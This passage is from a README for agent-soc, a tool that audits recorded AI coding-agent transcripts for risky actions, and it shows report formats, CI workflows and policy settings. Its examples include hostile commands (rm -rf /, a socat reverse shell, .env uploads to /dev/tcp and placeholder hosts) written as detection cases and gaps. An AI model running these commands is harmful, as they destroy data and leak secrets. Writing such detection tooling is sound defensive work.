SARIF percent-encodes transcript paths in primary and related locations so
filenames containing spaces, `#`, `?`, or literal `%` survive URI parsing.
JSON and Markdown retain the display paths.

JUnit XML is available with `--format junit` on stdout or `--junit FILE`.
Each finding becomes a failing `<testcase>` carrying the rule ID, severity,
category, transcript line, tool metadata, masked remediation guidance, and
summary/coverage counts. JUnit output omits transcript excerpts and matched
text so it can be consumed by CI systems without exposing more raw evidence.

Example report excerpt (generated from the synthetic fixture
`tests/fixtures/claude_code_suspicious.jsonl`):

```markdown
### [CRITICAL] ASOC-0002 · DESTRUCTIVE_RM — Recursive forced deletion \[tool: unknown\]

- **Category:** destructive-command
- **Confidence:** high
- **Evidence location:** `tests/fixtures/claude_code_suspicious.jsonl:7` (command, tool `Bash`)
- **Transcript timestamp:** 2026-01-15T10:00:07.000Z
- **Session ID:** `sess-suspicious-0001`
- **Match:** `root_or_system_target`

A shell command specifies \`rm\` with recursive and force flags. Severity is critical for root/home/system targets, high outside the workspace, medium for targets inside the workspace, and low in temporary directories. Tool status: unknown. Side effects are unverified.

```text
rm -rf /
```

**Remediation:** Verify which paths, if any, were deleted and check backups.
```

Tool output quotes are centered near the match, truncated, and passed through
secret redaction (`[REDACTED:...]`); URL userinfo/query strings are stripped.
Reports never contain the raw matched credential values produced by the
detectors.

### Baseline and policy quickstart

```bash
# 1) Scan with a built-in preset (no config file needed)
agent-soc scan path/to/session.jsonl --policy-preset strict --fail-on high

# 2) Scan with a policy file (repeatable tuning + custom rules in .agent-soc.toml)
agent-soc scan path/to/session.jsonl --config .agent-soc.toml --fail-on high

# 3) Baseline reviewed findings, then keep failing only on new matches
agent-soc scan path/to/session.jsonl --config .agent-soc.toml --write-baseline baseline.json
agent-soc scan path/to/session.jsonl --config .agent-soc.toml --baseline baseline.json --fail-on high
```

Policy files can also define custom `[[custom_rules]]` (command/path/url matchers). See [Policy configuration](#policy-configuration), [Baseline suppression](#baseline-suppression), and [Custom rules](https://github.com/cynkai/agent-soc/blob/main/docs/custom-rules.md).

## Shell completion

`agent-soc` can print deterministic completion scripts for bash, zsh, and fish.
The scripts cover subcommands and their main options.

```bash
# bash (current shell)
source <(agent-soc completion bash)

# zsh
agent-soc completion zsh > "${fpath[1]}/_agent-soc"

# fish
agent-soc completion fish > ~/.config/fish/completions/agent-soc.fish
```

Restart the shell or reload the completion file after writing it.

## Config audit quickstart (`agent-soc config-audit`)

Static, offline review of agent config files (not transcript scanning). It reads only the files you name (or the bundled example), starts no servers, contacts no endpoints, and reports fixed heuristic flags.

Supported config types (grounded in this repo):
- **MCP server config JSON** (`mcpServers`), e.g. `.mcp.json` / `mcp.json`.
- **Agent Skill files** (`SKILL.md`, YAML front matter + body).
- **Local config discovery** (`local`) for known Claude Code, Codex, Gemini CLI, OpenCode, and Cursor config locations (read-only).

```sh
# Try bundled synthetic examples (no local config needed)
agent-soc config-audit mcp --example
agent-soc config-audit skill --example
# From a checkout (no install): PYTHONPATH=src python -m agent_soc.config_audit mcp --example

# Review your own files (explicit paths; stdin also supported)
agent-soc config-audit mcp .mcp.json
agent-soc config-audit skill path/to/SKILL.md
agent-soc config-audit --fail-on findings mcp < .mcp.json   # exit 1 if flags found

# Find/review known local agent configs (project + home; read-only)
agent-soc config-audit local --project-only
```

Output is JSON with fixed flag labels only (no server names/commands/URLs/secrets echoed). Exit `0` = valid input (flags are informational unless `--fail-on findings`), exit `2` = invalid input/usage. See [docs/config-audit.md](https://github.com/cynkai/agent-soc/blob/main/docs/config-audit.md) for flags, privacy, pre-commit hooks, and limitations.

## Pre-commit hooks

[`.pre-commit-hooks.yaml`](https://github.com/cynkai/agent-soc/blob/main/.pre-commit-hooks.yaml)
defines three local hooks: `agent-soc` scans staged transcripts with
`agent-soc scan --fail-on high --` (exit `2` on high/critical findings),
`agent-soc-mcp` audits `.mcp.json`, and `agent-soc-skill` audits `SKILL.md`
(both with `--fail-on findings`, exit `1` on flags).

```yaml
# .pre-commit-config.yaml in your repository
repos:
  - repo: https://github.com/cynkai/agent-soc
    rev: REPLACE_WITH_TAG_OR_FULL_SHA  # release tag or full commit SHA containing the hooks
    hooks:
      - id: agent-soc
      - id: agent-soc-mcp
      - id: agent-soc-skill
```

```sh
pip install pre-commit
pre-commit install
pre-commit run --all-files   # check existing files once
```

`language: python` installs `agent-soc` from the pinned `rev` into a local
hook environment (installing it may need network access). Only matching staged
files are passed to the CLI (`pass_filenames: true`): `agent-soc` matches
`.jsonl`, `.jsonl.zst`, `.db`/`.sqlite`/`.sqlite3`, `session-*.json`, and
`api_conversation_history.json`; the config-audit hooks match `.mcp.json` and
`SKILL.md` at any depth. To use an already-installed `agent-soc` with a
`repo: local` hook instead, set `language: system` and
`entry: agent-soc scan --fail-on high --`.

## Real-time protection during agent sessions

`agent-soc` is local-first and read-only. It **does not block tool calls at runtime**; it risk-checks agent activity from recorded transcripts. Use it after the fact, or wire it into agent sessions for on-demand checks and automatic session-end guardrails.

| Mode | What it does | Blocks actions? |
| --- | --- | --- |
| **Scan past logs** (`scan` / `replay` / CI) | Audits recorded transcripts after a run; produces Markdown/JSON/SARIF/JUnit reports and offline replay. | No (after-the-fact audit) |
| **Risk-check during a session** (MCP server) | Exposes read-only tools (`scan_transcript`, `scan_latest`, `list_sessions`, `list_rules`) so an agent/client can inspect recent or selected transcripts on demand. Local stdio, no network calls. | No (read-only risk check) |
| **Local guardrail at session end** (Claude Code hook) | Runs `agent-soc hook` on `SessionEnd`, audits that session's transcript, and prints a short stderr message when findings meet the selected severity (default: high). SessionEnd cannot be blocked. | No (automatic end-of-session audit) |

For details, see [MCP server](https://github.com/cynkai/agent-soc/blob/main/docs/mcp.md), [Claude Code hook](https://github.com/cynkai/agent-soc/blob/main/docs/hooks.md), and [Claude Code plugin](https://github.com/cynkai/agent-soc/blob/main/docs/plugin.md).

### MCP server (risk-check during agent sessions)

Run a local stdio MCP server (JSON-RPC 2.0, Python stdlib only). An MCP-capable agent can call it during a session to scan transcripts/rules without leaving the machine.

```json
{
  "mcpServers": {
    "agent-soc": {
      "command": "agent-soc",
      "args": ["mcp"]
    }
  }
}
```

The MCP server keeps the explicit-inputs-only posture: it never loads discovered/global policy files. `scan_transcript` / `scan_latest` accept explicit `config`, `policy_preset`, `workspace`, `min_severity`, and `baseline` inputs; see [MCP scan policies](https://github.com/cynkai/agent-soc/blob/main/docs/mcp.md).

### Claude Code hook (local guardrail at session end)

Add `agent-soc hook` as a Claude Code `SessionEnd` hook to audit each session automatically when it ends:

```json
{
  "hooks": {
    "SessionEnd": [
      {
        "hooks": [
          {
            "type": "command",
            "command": "agent-soc hook",
            "timeout": 60
          }
        ]
      }
    ]
  }
}
```

This is a local, after-session guardrail (not a runtime blocker). To suppress reviewed findings, pass `--baseline FILE` from `agent-soc scan --write-baseline`; see [Claude Code hook](https://github.com/cynkai/agent-soc/blob/main/docs/hooks.md).

### Claude Code plugin (easy setup)

The plugin bundles the skill, SessionEnd hook, and local MCP server. Install the CLI first, then:

```sh
python3 -m pip install agent-soc
claude plugin marketplace add cynkai/agent-soc
claude plugin install agent-soc@agent-soc-marketplace
```

Start a new Claude Code session. See [Claude Code plugin](https://github.com/cynkai/agent-soc/blob/main/docs/plugin.md) for pause/remove and troubleshooting.

### Skill

`skills/agent-soc/SKILL.md` is a ready-to-use skill for coding agents (Claude Code and other clients that read `SKILL.md` folders). It instructs the agent to run `agent-soc scan`, interpret evidence, and avoid quoting secrets.

```bash
mkdir -p ~/.claude/skills
ln -s "$(pwd)/skills/agent-soc" ~/.claude/skills/agent-soc
```

The layout follows the common `skills/<name>/SKILL.md` convention used by skill-distribution CLIs such as `npx skills add`; check your CLI's current syntax and treat that channel as **not verified** by this release.

## Examples

- [`examples/session-audit.yml`](https://github.com/cynkai/agent-soc/blob/main/examples/session-audit.yml) — PR workflow that scans changed sessions with the composite action (`fail-on: high`) and prints aggregate severity counts.
- [`examples/session-audit-sarif.yml`](https://github.com/cynkai/agent-soc/blob/main/examples/session-audit-sarif.yml) — PR workflow that scans a transcript to SARIF, uploads it to GitHub Code Scanning, then exits with the scan result.
- [`examples/config-audit/mcp.json`](https://github.com/cynkai/agent-soc/blob/main/examples/config-audit/mcp.json) — Synthetic MCP config with placeholder servers showing flagged and unflagged config-audit cases.
- [`examples/config-audit/SKILL.md`](https://github.com/cynkai/agent-soc/blob/main/examples/config-audit/SKILL.md) — Synthetic skill used by the offline config-audit example (placeholder key/URL, not a real skill).
- [`examples/config-audit/README.md`](https://github.com/cynkai/agent-soc/blob/main/examples/config-audit/README.md) — Notes that the config-audit examples are fake, placeholder-only inputs.

## Use as a CI/PR gate

Use this when agent-generated code is proposed in a PR and you also have the
agent session transcript (JSONL/JSONL.zst/SQLite) captured by your workflow.
`agent-soc` audits the recorded session after the fact; it does not block tool
calls at runtime.

**Exit codes (CI gate):** `0` = no findings at/above threshold (and no scan
error), `2` = findings met `--fail-on` threshold, `1` = error (invalid input,
config/baseline error, unreadable/skipped input, or strict-coverage failure).

### Choosing a `--fail-on` threshold

`scan --fail-on <severity>` (default `none`) exits `2` when any finding is at or above the chosen severity (`critical` > `high` > `medium` > `low` > `info`).

- `high` — practical CI gate: block high/critical findings while still reporting lower-severity ones.
- `medium` — stricter gate or scheduled audit when you want earlier signal.
- `low` / `info` — audit mode; review manually because lower-severity rules can be noisy.
- `none` — no finding-based gate; exit code still reports scan errors (`1`).

Pick the lowest severity you are willing to block on, then reduce noise with policy controls (`--min-severity`, rule overrides/disable, baselines) instead of raising the threshold blindly.

### GitHub Actions (copy-paste)

Copy this workflow into `.github/workflows/agent-soc.yml` (also available as
[`examples/session-audit.yml`](https://github.com/cynkai/agent-soc/blob/main/examples/session-audit.yml)).
It uses the composite action in [`action.yml`](https://github.com/cynkai/agent-soc/blob/main/action.yml), which installs
`agent-soc` from the action checkout and publishes aggregate counts only.

```yaml
name: Agent session audit
on: pull_request

permissions:
  contents: read

jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          # Changed-session discovery diffs against the event base.
          fetch-depth: 0
          persist-credentials: false
      - uses: cynkai/agent-soc@v0.4.1
        id: audit
        with:
          fail-on: high
          csv: findings.csv
      - name: Show aggregate counts
        if: always()
        env:
          COUNTS: ${{ steps.audit.outputs.by-severity }}
        run: echo "$COUNTS"
```

Action inputs/outputs (grounded in `action.yml`): `path` (explicit file/dir/db,
one per line; empty = changed session files), `changed`, `base`, `fail-on`
(`none|info|low|medium|high|critical`, default `high`), `min-severity`,
`workspace`, `config`, `policy-preset` (`default|relaxed|strict`), `baseline`,
`strict-coverage`, `csv`, `python-version`. Outputs: `findings`, `by-severity`,
`sessions`, `tool-calls`, `coverage`, `exit-code`, `csv-path`. See
[GitHub Action usage](https://github.com/cynkai/agent-soc/blob/main/docs/action.md) for privacy notes and limitations.

### CLI gate (any CI)

```bash
# Install (pinned example)
python -m pip install "agent-soc==0.4.1"

# Fail the job on high/critical findings (exit 2). Exit 1 means scan/config error.
agent-soc scan path/to/session.jsonl --fail-on high --format json --json report.json --md report.md
```

Useful CI options (supported by `scan`): `--fail-on <severity>`, `--quiet`,
`--summary`, `--strict-coverage`, `--baseline FILE`, `--config FILE`,
`--no-config`, `--policy-preset default|relaxed|strict`, `--min-severity`,
`--format json|md|sarif|junit`, and `--json/--md/--sarif/--junit FILE` report
outputs. The repository's own CI runs clean/suspicious fixtures expecting exit
`0` and `2`.

### Upload findings to GitHub Code Scanning (SARIF)

The composite action above publishes aggregate counts only. To show findings in
GitHub Code Scanning, run the CLI to produce a SARIF file and upload it with
[`github/codeql-action/upload-sarif`](https://github.com/github/codeql-action/tree/main/upload-sarif).
`agent-soc scan` exits `0` when clean, `2` when findings meet `--fail-on`, and
`1` on scan/config/input errors; write the SARIF file and upload it before
failing the job so Code Scanning still receives the results.

Copy this workflow into `.github/workflows/agent-soc-sarif.yml` (also available
as [`examples/session-audit-sarif.yml`](https://github.com/cynkai/agent-soc/blob/main/examples/session-audit-sarif.yml)):

```yaml
name: Agent session audit (SARIF)
on: pull_request

permissions:
  contents: read
  security-events: write

jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false

      - uses: actions/setup-python@v7
        with:
          python-version: "3.12"

      - name: Install agent-soc
        run: python -m pip install --disable-pip-version-check --no-input "agent-soc==0.4.1"

      - name: Scan session transcript
        id: scan
        shell: bash
        run: |
          set +e
          agent-soc scan --no-config path/to/session.jsonl --fail-on high --sarif results.sarif --quiet
          status=$?
          echo "exit_code=$status" >> "$GITHUB_OUTPUT"
          exit 0

      - name: Upload SARIF to GitHub Code Scanning
        if: always() && hashFiles('results.sarif') != ''
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: results.sarif

      - name: Report scan result
        if: steps.scan.outputs.exit_code != '0'
        run: exit "${{ steps.scan.outputs.exit_code }}"
```

Replace `path/to/session.jsonl` with your transcript file, directory, or
OpenCode database path (or pass several paths). The example uses `--no-config`,
`--fail-on high`, and `--sarif` (SARIF 2.1.0); add other supported `scan`
options such as `--config`, `--policy-preset`, `--baseline`, or
`--strict-coverage` as needed.

## Policy configuration

Optional policy files are discovered automatically:

- Global: `$XDG_CONFIG_HOME/agent-soc/config.toml` (or `~/.config/agent-soc/config.toml`)
- Project: `.agent-soc.toml` in the current directory

Policy files must be regular files of at most **1 MiB** (1,048,576 bytes).
Symlinks and other non-regular files (such as FIFOs or directories) are refused
with a config error, and oversized files are rejected before parsing. Limit and
file-type diagnostics never include file contents.

When both exist, project values override global values by key (`severity_overrides`
are also replaced by key, so a project can clear or replace a global override).
Conflicting cross-source settings (for example a rule disabled globally but
severity-overridden by the project) resolve in favor of the higher-precedence
source.

```toml
# Allowed write root; defaults to the transcript's recorded cwd
workspace = "/home/me/project"

# Glob patterns for intentional writes outside the workspace
# (sensitive-path and escalation rules still apply unless disabled)
allow_write = ["~/scratch/**"]

# Domains (and subdomains) exempt from network findings
allow_domains = ["docs.python.org", "github.com"]

# Turn off noisy rules for your workflow
disable_rules = ["OUTBOUND_NETWORK"]

min_severity = "low"

[severity_overrides]
DESTRUCTIVE_RM = "medium"
```

`--config FILE` selects a single policy without merging it with discovered
global/project files. `--no-config` skips automatic discovery only, so an
explicit `--config` still applies in either argument order. After the file
passes validation, a nonempty `--workspace` and an explicit `--min-severity`
override their respective fields.

Built-in policy presets can be selected with `--policy-preset`:

- `default` — identity preset (no rule or severity adjustments; same as no preset)
- `relaxed` — raises `min_severity` to `medium` and disables `OUTBOUND_NETWORK`
- `strict` — keeps `min_severity` at `info` and raises selected rules:
  `OUTBOUND_NETWORK` to `medium`; `GIT_HISTORY_REWRITE`,
  `INSTRUCTION_FILE_MODIFIED`, `PERMISSION_WIDENING`, `SUDO_EXECUTION`,
  `TRUSTED_AUTOMATION_MODIFIED`, and `WRITE_OUTSIDE_WORKSPACE` to `high`

Presets are scoped policy baselines (rule enablement/severity adjustments only)
and are the lowest-precedence layer. Discovered or explicit config overrides
preset values, and CLI `--workspace` / `--min-severity` still apply after policy
loading. When no preset is selected, behavior is unchanged.

An empty workspace string uses the transcript cwd. Severity values are
`info`, `low`, `medium`, `high`, or `critical`. Invalid TOML, unknown top-level
keys, unknown rule IDs, empty list entries, duplicate `disable_rules`, conflicting
disable/override settings, wrong field types and invalid severities stop the scan
with exit code 1, even for fields overridden on the command line. Normal scans
report config errors on stderr. `--summary` suppresses diagnostics and returns
zero counts.

## Baseline suppression

Use a baseline to suppress known findings while keeping new findings visible:

```bash
# Generate a secret-free baseline from a scan
agent-soc scan <transcript> --write-baseline baseline.json

# Suppress only matching baseline findings (new findings still fail --fail-on)
agent-soc scan <transcript> --baseline baseline.json --fail-on high
```

The baseline stores deterministic fingerprints and non-secret scope metadata
(rule, transcript, line, location, matched label). It never stores excerpts or
raw secret values. A known finding stays suppressed when its session grows or
moves to another folder.

The MCP tools `scan_transcript` and `scan_latest` accept an optional `baseline`
input with the same behavior as `scan --baseline`. Relative paths resolve
against the server working directory; reports include `baseline_suppressed`
and the same baseline warnings when a baseline is supplied.

## How it works

1. **Parse** — `src/agent_soc/parsers/claude_code.py` reads Claude Code JSONL:
   `assistant` messages carry `tool_use` blocks (`name`, `input`, `id`);
   `user` messages carry matching `tool_result` blocks. Malformed lines are
   reported as warnings instead of aborting. No transcript contents are copied
   into the repository or sent anywhere.
2. **Evaluate** — `src/agent_soc/rules.py` applies the rules above in session
   order, using the transcript `cwd` (or `--workspace`) for scope checks and a
   lightweight shell splitter for `Bash` commands.
3. **Report** — `src/agent_soc/report.py` emits JSON (schema `1.0`) and
   Markdown with severity, confidence, transcript path/line/timestamp/tool,
   masked excerpt, related evidence, rule-specific remediation guidance, warnings, and limitations.

All processing is local. The package contains no telemetry and makes no
outbound network connections; `mcp` only speaks JSON-RPC over stdio.

## Limitations

JSONL detection and parsing each read up to **256 MiB per file** after
decompression (including line endings), plus a one-byte EOF probe. Each
record may contain **8 MiB** of UTF-8 bytes excluding its line ending.
At either limit, only complete records within budget are audited and the
remaining input is skipped. A limit breach produces an incomplete audit.
Use `scan --strict-coverage` to fail on partial or skipped input. These
limits include Codex `.jsonl.zst` and do not cap SQLite or total process memory.

Read these before relying on a report:

- **Pattern-based secrets only.** Known credential prefixes, fields and options
  whose name says that they hold a credential, such as `dbPassword`,
  `--api-key` or `curl -u user:...`, and the password options of common commands,
  such as `sshpass -p` and `mysql -p...`, are detected; novel formats, other names,
  partial values, encoded secrets, and secrets inside binaries are missed. A value
  that reads as code, a path, a message or a sample, such as `token = getToken()`
  or `Authorization: Bearer test-token`, is not reported, so a token or password
  that consists of words can be missed. A string inside such code, as in
  `token = os.getenv("API_TOKEN", "...")`, is reported only if it looks random. A
  private key is reported if a line of the key follows its first line.
- **Shell analysis is heuristic.** Commands are split and tokenized, not
  executed or fully parsed. Obfuscation, variables, aliases, scripts,
  subprocesses, interpreters, and non-`Bash` tools can evade detection; benign
  text resembling a command can trigger a finding.
- **Workspace scope is inferred** from the transcript `cwd` or `--workspace`.
  Legitimate work outside it is flagged, and writes done indirectly (scripts,
  `cp`/`mv`, package managers) are not attributed to the agent.
- **Network findings are command-level.** They do not inspect packets or prove
  data was transmitted; HTTPS payloads, DNS tunnels, and custom clients are
  not inspected.
- **Transcripts can be incomplete, edited, or truncated**, and formats are
  undocumented and may change. No findings does **not** prove a session was
  safe.
- **No prevention.** `agent-soc` only audits recorded transcripts; it does not
  block tool calls or sandbox agents.
- CLI `scan` and MCP `scan_transcript` accept Claude Code JSONL, Codex
  `session_meta` and `response_item` calls/results in JSONL or JSONL.zst,
  and OpenCode SQLite databases (`.db`, `.sqlite`, `.sqlite3`).
  A Codex `exec` script is listed as the commands, file changes and MCP calls
  that Codex recorded for it. Older rollouts and the history copied into a
  subagent's file have no such records, so there only the text that a script
  printed is checked for secrets. Commands typed by the user are not listed.
  A forked Codex subagent's file starts with a copy of its parent's history.
  Those calls keep the parent's session ID, and are reported from the parent's
  file alone when the same scan includes it.
  Directory scans via `scan <dir>` include JSONL, JSONL.zst and `opencode.db`.
  CLI `scan --latest` and MCP `scan_latest` accept `source` (`claude-code`
  default, `codex`, `opencode`, or `all`) along with `claude_dir`, `codex_dir`,
  and `opencode_db`. For metadata-only listing, use
  `agent-soc sessions --source all --search rollout --limit 10`.
  Source defaults to `claude-code`. Choose `codex` for `~/.codex/sessions`
  (override with `--codex-dir`), or `opencode` for
  `$XDG_DATA_HOME/opencode/opencode.db` / `~/.local/share/opencode/opencode.db`
  (override with `--opencode-db`, which also accepts a backup file or a
  directory of `*.db`/`*.sqlite`/`*.sqlite3` backups). Search matches displayed
  paths without regard to case before the newest-first limit. MCP
  `list_sessions` accepts `source`, `claude_dir`, `codex_dir`, `opencode_db`,
  and `search` too. MCP `scan_latest` and `list_sessions` also accept optional
  `since` and `until` strings (a duration like `24h`, `7d`, `2w` or a local
  date like `2026-12-20`), matched inclusively against file modification time;
  OpenCode databases are matched as one file. For OpenCode, live SQLite databases with `-wal`/`-journal`
  sidecars are opened read-only (`mode=ro`) with a single warning because a
  concurrent writer can race the snapshot; clean backups without sidecars are
  opened with `mode=ro&immutable=1`. Both legacy `session`/`part` tables and
  newer `session_v2`/`session_message`/`session_part` tables are parsed.
  Evidence line numbers refer to `part.rowid` (legacy) or `session_part.rowid` (v2). Unknown
  events may be skipped. Shell redirection is heuristic, especially for nested
  scripts and heredocs.

```bash
agent-soc scan rollout.jsonl rollout.jsonl.zst opencode.db
```

## Roadmap

Open work, with the most useful items first. The examples show what `main` did on
2026-12-30.

**Rules added after 0.4.1**

- **Use the parsed commands.** Some of these rules split or search the text of a
  command themselves. The older rules get each command from `_follow_scripts` in
  `rules.py`.
  - They miss a command on the second line, as in `echo a` followed by
    `ngrok http 3000`: `ACTIVE_RECON_SCAN`, `ANTI_FORENSICS`, `REMOTE_TUNNEL`,
    `SCREEN_CAPTURE_COMMAND`, `SHADOW_COPY_DELETION`, `SHELL_ENV_HIJACK` and
    `WINDOWS_EVENT_LOG_CLEAR`.
  - They report text that is only printed, searched for or committed, as in
    `git commit -m "Document ufw disable"`: `CLOUD_METADATA_ACCESS`,
    `CRYPTO_MINER_EXECUTION`, `DYNAMIC_LINKER_INJECTION`, `FIREWALL_DISABLEMENT`,
    `MAC_POLICY_DISABLEMENT`, `PASSWORD_DUMP_ATTEMPT`, `PERSISTENCE_MECHANISM`,
    `REMOTE_DESKTOP_ENABLEMENT`, `REVERSE_SHELL`, `SECURITY_TOOL_DISABLEMENT` and
    `WINDOWS_EVENT_LOG_CLEAR`.
- **Report one action once.** `ufw disable` is a `FIREWALL_DISABLEMENT` and a
  `SAFETY_CHECK_DISABLED`, and `aws s3 rb s3://bucket --force` is a
  `CLOUD_RESOURCE_DELETION` and a `DATA_DESTRUCTION`. `TOKEN=$(gh auth token)` is high
  in `CLOUD_CREDENTIAL_HARVEST`, but low in `CREDENTIAL_ACCESS`, because the token is
  not printed.

**Reports that are easier to read**

- **Group writes outside the workspace.** Twelve new files in one folder give twelve
  medium `WRITE_OUTSIDE_WORKSPACE` findings. The first one in a folder is enough. The
  notes and plans of Claude Code itself (`~/.claude/projects/*/memory/`,
  `~/.claude/plans/`) can be low.
- **Show the part that matched.** The excerpt of a long command ends after 180
  characters, often before the reason for the finding. `DESTRUCTIVE_RM` shows the right
  command. `REMOTE_CODE_EXECUTION`, `REVERSE_SHELL`, `SELF_PERMISSION_CHANGE`,
  `SENSITIVE_PATH_WRITE`, `WRITE_OUTSIDE_WORKSPACE` and others do not. Secrets have to
  be masked before the text is cut.

**Detection gaps**

- **Remote shells:** `socat TCP:host:4444 EXEC:/bin/sh` is not reported. Python code
  with `socket` and `os.dup2` is only a low `OUTBOUND_NETWORK`.
- **Uploads:** `cat .env > /dev/tcp/host/4444` is only a medium
  `WRITE_OUTSIDE_WORKSPACE`. `while read l; do curl "https://x.example/$l"; done < .env`
  and `cat .env | xargs -I{} curl https://x.example/{}` count as plain requests.
- **Credentials that are neither reported nor masked:** the passwords of `zip -P`,
  `unzip -P`, `7z -p`, `ldapsearch -w`, `htpasswd -b` and `smbclient -U user%...`, blocks
  in YAML (`password: |`), lists (`tokens = ["..."]`) and Makefiles
  (`API_TOKEN := ...`). The sample `sk-1234567890abcdef...`, on the other hand, is
  reported.
- **Commands that print credentials:** `docker inspect`, `docker compose config`,
  `terraform output` and `echo "${GITHUB_TOKEN:0:20}"`.
- **Commands that destroy data:** `ALTER TABLE ... DROP COLUMN`, `UPDATE` without
  `WHERE`, `git stash drop`, `git gc --prune=now` and `git worktree remove --force`.
- **Nested commands:** `curl -k` in `ssh host "..."` is missed. So are
  `"$(case $x in a) rm -rf /etc;; esac)"` and a script that Python code writes and the
  shell then runs.

## Development

```bash
python -m venv .venv
.venv/bin/python -m pip install -e '.[dev]'
.venv/bin/python -m pytest
```

Tests use only synthetic fixtures in `tests/fixtures/` (`claude_code_clean.jsonl`
and `claude_code_suspicious.jsonl`); no real user transcripts, keys, or session
data are committed.

Competitive research, the gap this project targets, transcript format notes,
and distribution rationale live in [`docs/RESEARCH.md`](https://github.com/cynkai/agent-soc/blob/main/docs/RESEARCH.md).

## Changelog & releases

- [CHANGELOG.md](https://github.com/cynkai/agent-soc/blob/main/CHANGELOG.md) — version-by-version changes
- [GitHub Releases](https://github.com/cynkai/agent-soc/releases) — tagged releases and downloads (latest: [v0.4.1](https://github.com/cynkai/agent-soc/releases/tag/v0.4.1))
- [Release runbook](https://github.com/cynkai/agent-soc/blob/main/docs/releasing.md) — maintainer publish steps

## Security

To report a vulnerability, follow [SECURITY.md](https://github.com/cynkai/agent-soc/blob/main/SECURITY.md). Please do not open a public issue for security problems.

## Contributing

Bug reports, fixes, and rule improvements are welcome. See [CONTRIBUTING.md](https://github.com/cynkai/agent-soc/blob/main/CONTRIBUTING.md) for local setup, test/lint commands, and PR expectations.

## License

MIT — see [LICENSE](https://github.com/cynkai/agent-soc/blob/main/LICENSE).

---

## 한국어 요약

**agent-soc**은 AI 코딩 에이전트(현재 Claude Code, Codex, OpenCode 지원)의 세션 기록을
로컬에서 읽어, 실제로 어떤 도구가 호출되었는지 복원하고 위험 행동의 증거를
보고하는 경량 보안 감사 CLI입니다. 차단·개입 도구가 아니라 사후 감사 도구이며,
외부로 아무 데이터도 보내지 않고 보고서의 민감한 원문은 마스킹합니다.

### 탐지 항목

- **시크릿 노출**: 도구 출력·파일 쓰기·셸 명령에 나타난 알려진 토큰 형식과
  `dbPassword: ...`, `--password ...`, `curl -u user:...` 형태의 자격증명
  (`SECRET_IN_TOOL_OUTPUT`, `SECRET_IN_FILE_WRITE`, `SECRET_IN_COMMAND`).
- **자격증명 읽기**: 개인 키, `~/.aws/credentials`, 키체인, 브라우저 쿠키,
  `~/.codex/auth.json`, `.env`를 읽거나 `gh auth token`처럼 토큰을 출력하는 명령
  (`CREDENTIAL_ACCESS`). `source .env`와 `grep -c KEY .env`는 제외합니다.
- **파괴적 명령**: `rm -rf`(대상에 따라 critical/high/medium/low), `curl | bash`,
  `chmod 777`, `mkfs`/`dd`/포크밤, `git push --force`/`reset --hard`.
- **데이터 삭제**: `DROP TABLE`, `prisma migrate reset`, `terraform destroy`,
  `aws s3 rb`, `gh repo delete` 같은 명령(`DATA_DESTRUCTION`), 그리고 클라우드
  리소스 삭제(`CLOUD_RESOURCE_DELETION`)와 데이터베이스 삭제
  (`DATABASE_DESTRUCTION`)를 세분화해 함께 보고합니다.
- **안전 검사 건너뛰기**: `git commit --no-verify`, `gh pr merge --admin`, `curl -k`,
  `docker run --privileged`, `ufw disable` 같은 명령(`SAFETY_CHECK_DISABLED`),
  그리고 컨테이너의 호스트 접근(`--privileged`, `--pid=host`, `--network=host`,
  `--cap-add`, 호스트 `/` 또는 Docker 소켓 바인드 마운트)은
  `CONTAINER_HOST_ACCESS`로도 보고합니다.
- **범위 밖 파일 쓰기**: 세션 `cwd`(또는 `--workspace`) 밖의 쓰기(`/tmp` 같은
  임시 폴더의 파일은 제외), 그리고 `~/.ssh`, `~/.aws`, `/etc`, 셸 시작 파일 등
  민감 경로 쓰기.
- **외부 전송 시도**: 업로드 플래그가 있는 `curl`/`wget`, `nc`/`scp`/`rsync`,
  인라인 HTTP 클라이언트, `WebFetch`(쿼리 마스킹). 민감 정보 접근 후 전송이
  이어지면 `POSSIBLE_EXFIL_CHAIN` 상관 신호를 냅니다. `localhost`로 보내는
  요청은 제외합니다.
- **권한 자기 확장**: `.claude/settings*.json`, `.mcp.json`, `.codex/config.toml`
  수정, `--dangerously-skip-permissions`/`--yolo` 플래그, `CLAUDE.md`/`AGENTS.md`
  수정, CI 워크플로·git hook 수정.

### 사용법

```bash
python -m pip install agent-soc
agent-soc scan --latest                 # 가장 최근 Claude Code 세션 감사 (Markdown)
agent-soc scan <transcript.jsonl> --json report.json --md report.md
agent-soc scan <transcript.jsonl> --quiet --fail-on high   # high 이상이면 exit 2
agent-soc replay --latest -o replay.html  # 가장 최근 세션을 오프라인 HTML로 재생
agent-soc sessions --limit 10           # 로컬 세션 목록 (메타데이터만)
agent-soc rules                         # 규칙과 한계 설명
agent-soc mcp                           # 로컬 stdio MCP 서버
agent-soc config-audit mcp < .mcp.json  # 명시적으로 넘긴 설정만 검토 (트랜스크립트 스캔과 별개)
```

### 에이전트 연동

- **Claude Code 훅**: `agent-soc hook`을 `SessionEnd` 훅으로 등록하면 세션이 끝날
  때마다 감사하고, high 이상이 있으면 한 줄로 알려 줍니다
  ([설정 방법](https://github.com/cynkai/agent-soc/blob/main/docs/hooks.md)).
- **스킬**: `skills/agent-soc/SKILL.md`를 에이전트 스킬 디렉터리(예:
  `~/.claude/skills/agent-soc`)에 복사하거나 심볼릭 링크합니다.
- **MCP**: `agent-soc mcp`를 stdio MCP 서버로 등록하면 `scan_transcript`,
  `scan_latest`, `list_sessions`, `list_rules` 도구를 에이전트가 호출할 수
  있습니다. `scan_transcript`와 `scan_latest`는 선택적 `baseline` 입력(기준선
  JSON 파일 경로)도 받으며, 상대 경로는 서버 작업 디렉터리를 기준으로 해석합니다.
  `scan_latest`와 `list_sessions`는 선택적 `since`/`until` 입력(`24h`, `7d`, `2w` 같은
  기간 또는 `2026-12-20` 같은 로컬 날짜)을 받아 수정 시각이 기준 이상/이하인 세션만
  선택하며, OpenCode 데이터베이스는 하나의 파일로 간주해 전체를 검사합니다.
  `scan_transcript`와 `scan_latest`는 선택적 `config`(정의된 정책 TOML 파일 경로)과
  `policy_preset`(`default`, `relaxed`, `strict`) 입력도 받습니다. MCP 서버는
  명시적 입력 전용 동작을 유지하며, 발견(전역/프로젝트) 정책 파일은 로드하지
  않습니다. preset은 가장 낮은 우선순위 정책 계층이고, 명시적 config, `workspace`,
